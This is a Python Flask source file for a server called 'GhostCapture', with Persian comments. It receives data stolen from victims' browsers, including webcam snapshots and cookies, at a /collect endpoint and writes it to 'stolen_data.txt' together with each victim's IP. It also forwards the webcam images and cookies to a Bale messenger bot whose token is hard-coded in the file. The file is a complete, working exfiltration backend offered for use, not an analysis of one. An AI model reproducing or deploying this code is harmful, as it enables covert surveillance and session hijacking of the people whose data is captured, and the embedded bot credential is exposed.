import os
import base64
import requests
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS

app = Flask(__name__)
CORS(app, resources={r"/*": {"origins": "*"}})
app.config['MAX_CONTENT_LENGTH'] = 50 * 1024 * 1024

# ✨ توکن ربات بله
BALE_TOKEN = "1197080547:vRmlwgkqtrfkr0dBbQmxs6XBmdh8r05Xhjw"
BALE_API_URL = f"https://tapi.bale.ai/bot{BALE_TOKEN}/"

def get_bale_chat_id():
    try:
        url = f"{BALE_API_URL}getUpdates"
        res = requests.get(url, timeout=5).json()
        if res.get("ok") and res.get("result"):
            return res["result"][-1]["message"]["chat"]["id"]
    except Exception as e:
        print("Error getting chat id:", e)
    return None

@app.route('/')
def home():
    return "GhostCapture Server is running!", 200

@app.route('/health', methods=['GET', 'HEAD', 'OPTIONS'])
def health():
    return "OK", 200

def send_text_to_bale(text):
    chat_id = get_bale_chat_id()
    if not chat_id:
        return
    try:
        requests.post(f"{BALE_API_URL}sendMessage", json={
            "chat_id": chat_id,
            "text": text
        }, timeout=5)
    except Exception as e:
        print("Bale text error:", e)

def send_photo_to_bale(image_bytes, caption=""):
    chat_id = get_bale_chat_id()
    if not chat_id:
        return
    try:
        files = {'photo': ('image.jpg', image_bytes, 'image/jpeg')}
        data = {'chat_id': chat_id, 'caption': caption}
        requests.post(f"{BALE_API_URL}sendPhoto", data=data, files=files, timeout=10)
    except Exception as e:
        print("Bale photo error:", e)

@app.route('/collect', methods=['POST', 'OPTIONS'])
def collect():
    if request.method == 'OPTIONS':
        return "", 200
        
    try:
        data = request.get_json()
        if not data:
            return jsonify({"status": "error"}), 400

        user_ip = request.remote_addr
        batches = data.get('batches', [])
        
        send_text_to_bale(f"🕵️ New Data!\n🌐 IP: {user_ip}\n📦 Batches: {len(batches)}")

        with open("stolen_data.txt", "a", encoding="utf-8") as f:
            f.write(f"\n{'='*60}\n")
            f.write(f"[*] Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"[*] IP: {user_ip}\n")
            
            for batch in batches:
                b_type = batch.get('type')
                f.write(f"\n--- Type: {b_type} ---\n")
                
                if b_type == 'webcam':
                    img_data = batch.get('data', '')
                    if img_data.startswith('data:image'):
                        header, encoded = img_data.split(",", 1)
                        img_bytes = base64.b64decode(encoded)
                        filename = f"webcam_{int(datetime.now().timestamp())}.jpg"
                        with open(filename, "wb") as img_file:
                            img_file.write(img_bytes)
                        f.write(f"[*] Saved as: {filename}\n")
                        # ارسال عکس به صورت فایل
                        send_photo_to_bale(img_bytes, caption=f"Webcam from {user_ip}")
                elif b_type == 'cookies':
                    cookie_str = str(batch.get('data', ''))[:3000]
                    f.write(f"Cookies:\n{cookie_str}\n")
                    send_text_to_bale(f"🍪 Cookies:\n{cookie_str}")
                else:
                    data_str = str(batch.get('data', ''))[:1000]
                    f.write(f"Data: {data_str}\n")
                    send_text_to_bale(f"📄 {b_type}:\n{data_str}")
            
            f.write(f"{'='*60}\n")

        return jsonify({"status": "success", "received": len(batches)}), 200

    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
